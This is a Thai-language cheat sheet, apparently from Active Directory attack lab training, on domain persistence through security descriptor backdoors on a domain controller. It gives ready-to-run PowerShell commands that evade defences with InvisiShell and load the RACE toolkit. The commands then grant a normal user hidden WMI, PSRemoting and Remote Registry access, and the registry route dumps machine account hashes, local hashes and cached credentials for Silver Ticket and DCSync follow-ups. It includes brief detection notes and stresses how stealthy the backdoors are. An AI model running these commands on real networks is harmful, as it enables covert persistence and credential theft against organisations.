## 🚪 Security Descriptor Backdoor (WMI/PSRemoting/Registry)

## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Domain Persistence** — หลังได้ DA แล้ว แอบเพิ่มชื่อ user ธรรมดาเข้าไปในสิทธิ์ของ DC เพื่อกลับมาใช้งานได้โดยไม่ต้องเป็น Admin

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: **Domain Admin**
- เครื่องมือที่ต้องมี: **RACE.ps1**, **DAMP**
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - ชื่อ user ที่จะเพิ่มสิทธิ์ให้ เช่น `student1`
    - ชื่อ DC เช่น `dcorp-dc`

---

## ⚔️ คำสั่งโจมตี (Attack Command)

วิธีที่ 1: **WMI Backdoor** (รัน command บน DC ได้)

```powershell
# เปิด InvisiShell ก่อนเสมอ 
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat 


# โหลด RACE 
. C:\AD\Tools\RACE.ps1
```

```powershell
# ติดตั้ง
Set-RemoteWMI -SamAccountName student1 `
-ComputerName dcorp-dc `
-namespace 'root\cimv2' -Verbose

# ทดสอบในฐานะ studentx
Get-WmiObject -Class win32_operatingsystem `
-ComputerName dcorp-dc
```

วิธีที่ 2: **PSRemoting Backdoor** (เปิด shell บน DC ได้)

```powershell
# ติดตั้ง
Set-RemotePSRemoting -SamAccountName student1 `
-ComputerName dcorp-dc -Verbose

# ทดสอบในฐานะ studentx
Invoke-Command -ScriptBlock {whoami} `
-ComputerName dcorp-dc
```

วิธีที่ 3: **Remote Registry Backdoor** ⭐ (ดึง hash ได้โดยตรง)

```powershell
# ติดตั้ง
Add-RemoteRegBackdoor -ComputerName dcorp-dc -Trustee student1 -Verbose

# ดึง Machine Account Hash → เอาไปทำ Silver Ticket
Get-RemoteMachineAccountHash -ComputerName dcorp-dc -Verbose

# ดึง Local Account Hash
Get-RemoteLocalAccountHash -ComputerName dcorp-dc -Verbose

# ดึง Cached Credentials
Get-RemoteCachedCredential -ComputerName dcorp-dc -Verbose
```

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- **WMI** → รัน command บน DC ได้ในฐานะ user ธรรมดา
- **PSRemoting** → เปิด PowerShell session บน DC ได้
- **Registry** → ดึง Machine Account Hash, Local Hash, Cached Credentials ออกมาได้ → เอาไปทำ **Silver Ticket** ต่อได้ทันที

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- เอา **Machine Account Hash** ของ DC ไปทำ **Silver Ticket**
- ใช้ **PSRemoting/WMI** เพื่อรัน DCSync ดึง hash ใหม่รอบถัดไป

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- ACL ของ WMI namespace / PSRemoting / Registry มี user ที่ไม่ใช่ Admin แปลกปลอมอยู่
- Event **4662** — Object permission ถูกแก้ไข
- Event **4624** — Login จาก user ธรรมดาเข้า DC ซึ่งปกติไม่ควรเกิด

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **PSRemoting backdoor ไม่ stable** หลัง August 2020 patches — ควรใช้ WMI หรือ Registry แทน
- **Remote Registry อันตรายสุด** เพราะดึง hash ได้โดยตรงโดยไม่ต้องรัน code บน DC
- ซ่อนตัวได้ดีมาก เพราะ **ซ่อนอยู่ใน ACL** ที่ไม่มีใครคิดจะไปดู
- **ใช้ยากในแล็บ** เพราะต้องสลับ user มาเป็น studentx เพื่อทดสอบ แต่ในองค์กรจริงมีประโยชน์มากครับ